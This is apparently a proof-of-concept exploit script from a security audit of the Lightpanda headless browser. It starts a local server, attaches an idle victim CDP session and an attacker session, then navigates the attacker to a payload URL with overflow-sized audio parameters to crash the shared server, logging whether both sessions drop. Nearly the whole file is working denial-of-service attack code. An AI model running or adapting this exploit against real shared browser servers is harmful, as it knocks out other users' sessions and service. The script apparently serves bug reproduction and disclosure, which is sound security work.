#!/usr/bin/env python3
"""LP-AUDIO-01: prove one attacker page kills a shared server while an unrelated
CDP session is idle. Starts its own server, runs N cycles, prints a transcript."""
import json, os, subprocess, sys, time, urllib.request
import websocket

BIN = sys.argv[1] if len(sys.argv) > 1 else "/tmp/lp-fast/bin/lightpanda"
PORT = int(sys.argv[2]) if len(sys.argv) > 2 else 9333
CYCLES = int(sys.argv[3]) if len(sys.argv) > 3 else 3
PAY = "http://127.0.0.1:8099/matrix.html?frames=2147483648&ch=2147483648&copy=1&dst=4&plane=2147483647&count=1"
BASE = f"http://127.0.0.1:{PORT}"

def version():
    with urllib.request.urlopen(BASE + "/json/version", timeout=3) as r:
        return json.load(r)

def rpc(ws, mid, method, params=None, sid=None):
    m = {"id": mid, "method": method, "params": params or {}}
    if sid: m["sessionId"] = sid
    ws.send(json.dumps(m))
    while True:
        d = json.loads(ws.recv())
        if d.get("id") == mid: return d

def attach(ws, mid):
    t = rpc(ws, mid, "Target.getTargets")["result"]["targetInfos"]
    tid = t[0]["targetId"] if t else rpc(ws, mid+1, "Target.createTarget", {"url": "about:blank"})["result"]["targetId"]
    sid = rpc(ws, mid+2, "Target.attachToTarget", {"targetId": tid, "flatten": True})["result"]["sessionId"]
    return tid, sid

for cyc in range(1, CYCLES + 1):
    log = open(f"/tmp/serve-multi-{cyc}.log", "wb")
    p = subprocess.Popen([BIN, "serve", "--host", "127.0.0.1", "--port", str(PORT)],
                         stdout=log, stderr=subprocess.STDOUT)
    for _ in range(50):
        try:
            v = version(); break
        except Exception:
            time.sleep(0.1)
    else:
        raise SystemExit("server did not start")
    rss = int([l for l in open(f"/proc/{p.pid}/status") if l.startswith("VmRSS")][0].split()[1])
    print(f"[cycle {cyc}] server pid={p.pid} up, ws={v.get('webSocketDebuggerUrl','ws://127.0.0.1:%d/'%PORT)} VmRSS={rss}kB")

    a = websocket.create_connection(f"ws://127.0.0.1:{PORT}/", timeout=10, suppress_origin=True)
    atid, asid = attach(a, 1)
    print(f"[cycle {cyc}] victim session A attached: target={atid} session={asid} (idle)")

    b = websocket.create_connection(f"ws://127.0.0.1:{PORT}/", timeout=10, suppress_origin=True)
    btid, bsid = attach(b, 11)
    print(f"[cycle {cyc}] attacker session B attached: target={btid} session={bsid}")
    b.send(json.dumps({"id": 20, "method": "Page.navigate", "params": {"url": PAY}, "sessionId": bsid}))
    print(f"[cycle {cyc}] B -> Page.navigate payload")

    closed = []
    t0 = time.time()
    while time.time() - t0 < 15 and len(closed) < 2:
        for name, ws in (("A", a), ("B", b)):
            if name in [c[0] for c in closed]: continue
            ws.settimeout(1)
            try:
                ws.recv()
            except websocket.WebSocketTimeoutException:
                pass
            except Exception as e:
                closed.append((name, repr(e)))
    print(f"[cycle {cyc}] closed: {closed}")
    for name, ws in (("A", a), ("B", b)):
        try: ws.close()
        except Exception: pass
    p.wait(timeout=10)
    print(f"[cycle {cyc}] server exit={p.returncode}")
    log.close()
    time.sleep(0.3)
    try:
        version(); print(f"[cycle {cyc}] BUG: server still alive")
    except Exception as e:
        print(f"[cycle {cyc}] post-attack /json/version: {e}")
    print(f"[cycle {cyc}] log tail: " + " ".join(open(f'/tmp/serve-multi-{cyc}.log', errors='replace').read().splitlines()[-3:]))
